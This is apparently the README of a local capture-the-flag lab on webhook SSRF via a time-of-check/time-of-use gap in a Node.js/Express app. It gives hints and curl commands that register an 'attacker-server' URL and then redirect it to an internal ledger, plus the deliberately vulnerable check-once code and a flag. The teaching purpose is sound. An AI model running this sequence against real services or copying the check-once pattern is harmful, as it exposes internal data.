# Webhook SSRF (TOCTOU) — Medium

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Medium — hostname validated once, at registration; never re-checked

## One-time setup

This tier needs a hostname to represent "a server you legitimately
own" — one that genuinely isn't internal, so it passes validation
honestly. Add this to `/etc/hosts` (one time):

```
127.0.0.1 attacker-server.example.com
```

## Real-World Context

The most famous version of this bug class is DNS rebinding — a
hostname that resolves to a safe IP when checked, then an internal one
by the time it's actually used, by exploiting DNS TTLs and the gap
between validation and use. Real DNS rebinding needs attacker-
controlled DNS infrastructure, which isn't practical to demonstrate in
a self-contained local lab. But the core lesson doesn't need DNS tricks
to be real: **you never control what happens at the other end of a URL
over time** — including a URL on a server you yourself registered
legitimately, if you (the attacker) are also the one who controls what
that server does next.

## Objective

EventHook now validates the registered webhook's hostname — internal
hosts are rejected outright. Get the internal ledger's content into a
delivery anyway, without ever registering an internal-looking URL.

Flag: `FLAG{webhook_ssrf_toctou_retarget_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12602
```

Visit: `http://localhost:12602`

## Tools to Use

- **Burp Suite** (Repeater) — register, trigger, reconfigure, trigger
  again; watch the delivery log change between the two triggers
- **curl** — drive the whole sequence directly

## Hints

1. Confirm registering the internal URL directly still fails.
2. `/my-endpoint` represents a URL on a server you legitimately
   control — register that instead. It passes validation honestly,
   because at this moment, it really isn't internal.
3. `/configure-my-endpoint` lets you change what your own endpoint does
   *after* you've already registered it — exactly like updating your
   real server's code would.
4. Trigger the event once before reconfiguring (harmless), then
   reconfigure, then trigger again.

## Curl Hints

```bash
# Register your own (currently harmless) endpoint:
curl -s -X POST http://localhost:12602/register-webhook \
  --data-urlencode "url=http://attacker-server.example.com:12602/my-endpoint"

# Reconfigure it to redirect to the internal target:
curl -s -X POST http://localhost:12602/configure-my-endpoint \
  --data-urlencode "redirectTo=http://localhost:19602/orders/internal-ledger"

# Trigger the event — delivery now follows your redirect:
curl -s -X POST http://localhost:12602/trigger-event
```

## What's Actually Happening (read after solving)

```js
app.post('/register-webhook', (req, res) => {
  if (isInternalHost(parsed.hostname)) { ... }   // ✅ checked once, here
  webhookUrl = url;
});
app.post('/trigger-event', async (req, res) => {
  const r = await fetch(webhookUrl);   // 🚨 never re-checked, ever
});
```

The validation logic itself is completely correct — it just only ever
runs at one moment in time, against a URL whose owner (you, in this
case) is free to change its behavior at any later moment. This is the
general shape of every TOCTOU bug: a check that was true when it ran
is treated as though it stays true forever. The fix is to re-validate
immediately before use, as close to the actual fetch as possible —
though as the hard tier shows, even that isn't automatically enough.
